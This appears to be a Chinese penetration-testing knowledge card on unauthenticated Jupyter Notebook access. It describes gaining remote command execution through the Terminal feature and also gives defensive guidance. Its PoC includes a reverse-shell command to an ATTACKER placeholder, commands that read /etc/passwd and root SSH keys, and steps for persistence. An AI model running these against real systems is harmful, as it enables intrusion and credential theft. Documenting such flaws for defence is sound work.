---
id: web-python-jupyter-notebook-unauth-terminal-rce
title: Jupyter Notebook 未授权访问：Terminal 直接执行任意命令
type: scenario
domain: web
path: web/python
technique: jupyter-notebook-unauth-terminal-command-execution
aliases:
- Jupyter 未授权访问
- Jupyter Notebook 8888 未配置密码
- Notebook New Terminal RCE
- Jupyter 任意代码执行
tags:
- python
- jupyter
- notebook
- unauthorized
- terminal
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V713
  verified_at: '2026-11-14T00:26:32+08:00'
  notes: 已对照原文 12028 核对：Jupyter Notebook 8888 未配置密码/token 时可直接进入 Web 界面，New → Terminal 创建控制台执行任意命令，与原文表述一致；卡内 REST API 与禁用 Terminal 细节为通用补充并已用'取决于版本与配置'限定。未验证点：原文无截图/执行回显，PoC 未复跑。
---

## 一句话结论

Jupyter Notebook 服务（默认 8888）在未设置密码/token 且对外可达时，任何人访问 Web 界面即可 `New → Terminal` 创建一个以服务运行用户身份执行的 shell，直接执行任意系统命令；同样也可新建 Notebook 用 Python 代码执行任意操作。

## 原理

- Jupyter Notebook 的 Web 服务本身承担代码执行职责：Notebook 内核可运行任意 Python，Terminal 功能直接调用 `pty`/shell 启动一个可交互终端。
- 认证依赖启动时生成的 token 或配置的密码；当管理员按教程关闭认证（`--NotebookApp.token=''`、`--NotebookApp.password=''`）、使用 `--allow-root` 且监听 `0.0.0.0` 时，访问者无需任何凭据即可进入 Dashboard。
- 进入后 “New → Terminal” 打开的命令行以 Jupyter 进程用户（常见为 root 或部署用户）运行，等价于该用户的本地 shell；也可通过 `/api/kernels`、`/api/terminals` 等 REST 接口程序化执行。
- 为什么是完整危害：Terminal/内核是设计功能，不需要任何漏洞或绕过，未授权访问直接等价于远程命令执行；若 Jupyter 以 root 运行则直接 root。

## 触发条件

- Jupyter Notebook/Server（含旧版 notebook、jupyter lab）端口可达，且未配置 token/密码或 token 被公开/弱口令。
- 服务监听 0.0.0.0 或可经反向代理到达；允许创建 Terminal（默认允许）。
- 运行用户具有攻击者所需权限（常见部署为 root）。

## 利用步骤

1. 访问 `http://target:8888/`，若直接进入 Dashboard（未要求 token/密码）即存在未授权。
2. 点击 `New → Terminal`（或访问 `/lab` 的 Terminal）。
3. 在终端执行 `id`、`cat /etc/passwd`、`cat /root/.ssh/id_rsa` 或反弹 shell 命令。
4. 也可通过 REST API 自动化：`GET /api/terminals` 创建终端并轮询输出（取决于版本与配置）。
5. 若以 root 运行，直接落地持久化（cron/ssh key）；否则按用户身份横向。

## PoC

```text
1) 浏览器访问 http://target:8888/  → 无需登录进入 Dashboard
2) New → Terminal
3) 在终端执行：
   id
   cat /etc/passwd
   bash -i >& /dev/tcp/ATTACKER/4444 0>&1
```

```bash
# 对应 REST 探测（部分版本）
curl -s http://target:8888/api/terminals
curl -s -X POST http://target:8888/api/terminals
```

## 变体与关联

- JupyterLab 的 `/lab` 同样提供 Terminal 与 Notebook；旧版 `notebook` 的 `/tree` 为入口。
- 若开了 token 但泄露在 URL/日志/分享链接中，可用 `?token=<token>` 直接登录。
- 与“配置不当的 Python 调试台/Streamlit/Gradio”类似，本质是暴露了代码执行面（可关联 `web-python-framework-flask-debug-pin-file-read-console-rce` 等调试控制台卡）。

## 检测与防御

- 设置强密码或 token，禁用匿名访问；不要监听 0.0.0.0，使用反向代理 + 认证。
- 以低权限用户运行 Jupyter；容器化隔离；禁用 Terminal（`c.ServerApp.allow_terminal = False`）。
- 监控 `/api/terminals`、`/api/kernels` 创建与子进程（shell）异常；限制 8888 端口暴露。
